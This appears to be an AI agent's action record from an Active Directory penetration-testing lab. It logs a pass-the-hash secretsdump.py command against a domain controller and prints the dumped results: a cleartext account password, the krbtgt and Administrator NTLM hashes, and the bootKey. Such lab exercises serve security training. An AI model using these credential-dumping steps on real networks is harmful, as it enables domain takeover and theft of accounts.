# Action Call Record

## Action

- Name: adjust_todolist
- Human Readable Thought: 

## Params

```json
{"@action":"adjust_todolist","todo_delta":{"close":[{"id":"dc02_ntds","outcome":"resolved","reason":"secretsdump.py -hashes \u003cCASTELBLACK 本地 Administrator NTLM\u003e Administrator@192.168.56.11 成功：启动 RemoteRegistry、bootKey 0x82ee58af282f7f45a0884477f1b4c952，输出 SAM(Administrator 500 同一哈希)、LSA(NORTH\\WINTERFELL$ 明文口令、DefaultPassword NORTH\\robb.stark:sexywolfy、DPAPI_SYSTEM、NL$KM) 与 DRSUAPI NTDS：krbtgt:502 NTLM 5c3960feb7b15ea2375ac21f4e827a8d、Administrator:500 dbd13e1c4e338284ac4e9874f7de6ef4 及全部 15 个域账号与 3 个机器账号哈希，转储文件 dc02_local.txt.ntds/.secrets/.kerberos 已落盘。","refs":["item_id:1279","item_id:1311","goad.cred.north_domain"]},{"id":"crack_asrep","outcome":"dismissed","reason":"无需破解：DC02 的 NTDS 转储已直接给出 brandon.stark 的 NTLM 84bbaa1c58b7f69d2192560a3f932129 及 AES/DES 密钥，明文口令不再是推进后续任务的必要条件；且环境中无 hashcat/john。该子目标已被更强的凭据来源取代。","refs":["item_id:1311","goad.cred.north_domain"]}],"current":null}}
```

